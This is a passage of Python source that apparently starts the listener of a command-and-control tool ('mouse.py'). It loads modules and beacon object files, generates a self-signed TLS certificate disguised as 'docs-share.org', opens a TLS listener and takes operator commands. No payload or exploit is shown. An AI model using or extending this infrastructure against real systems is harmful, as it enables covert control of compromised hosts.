    ctx.load_cert_chain(certfile=cert, keyfile=key)
    return ctx

def run():
    extra_args = _parse_argv(sys.argv)
    if extra_args:
        console.print(f"[-] Unknown arguments: {' '.join(extra_args)}", style="red3")
        console.print("[grey74]Usage: python3 mouse.py [--debug][/]", style="grey74")
        return
    load_modules()
    load_bofs()

    tls_enabled = False
    if os.path.exists(CERT_FILE) and os.path.exists(KEY_FILE):
        tls_enabled = True
        console.print("")
        console.print("═══════"*8, style="grey42")
        console.print(banner, style="red3")
        console.print("═══════"*8, style="grey42")
    else:
        print(f"[!] SSL Certs not found ({CERT_FILE}, {KEY_FILE}). Generating self-signed...")
        os.system(f'openssl req -x509 -newkey rsa:4096 -keyout {KEY_FILE} -out {CERT_FILE} -days 365 -nodes -subj "/CN=docs-share.org" 2>/dev/null')
        if os.path.exists(CERT_FILE):
            tls_enabled = True
            console.print(f"[*] Generated listener certs", style="dark_sea_green4")
            sys.stdout.flush()
        else:
             console.print("[!] Failed to generate certs. Exiting.", style="red3")
             return

    listener = _register_listener(
        _alloc_listener_name(),
        HOST,
        PORT,
        tls_enabled=tls_enabled,
        cert_file=CERT_FILE,
        key_file=KEY_FILE,
    )
    ok, start_msg = _start_listener(listener)
    console.print(start_msg, style="grey42" if ok else "red3")
    if ok:
        console.print("═══════"*8, style="grey42")
    sys.stdout.flush()

    input_thread = threading.Thread(target=command_input_thread, daemon=True)
    input_thread.start()

    try:
        while input_thread.is_alive():
            input_thread.join(timeout=0.5)
    except KeyboardInterrupt:
        console.print("\n[*] Stopping", style="red3")
    finally:
        with ACTIVE_LISTENERS_LOCK:
            listeners = list(ACTIVE_LISTENERS)
        for active_listener in listeners:
            _stop_listener(active_listener)

if __name__ == '__main__':
    run()
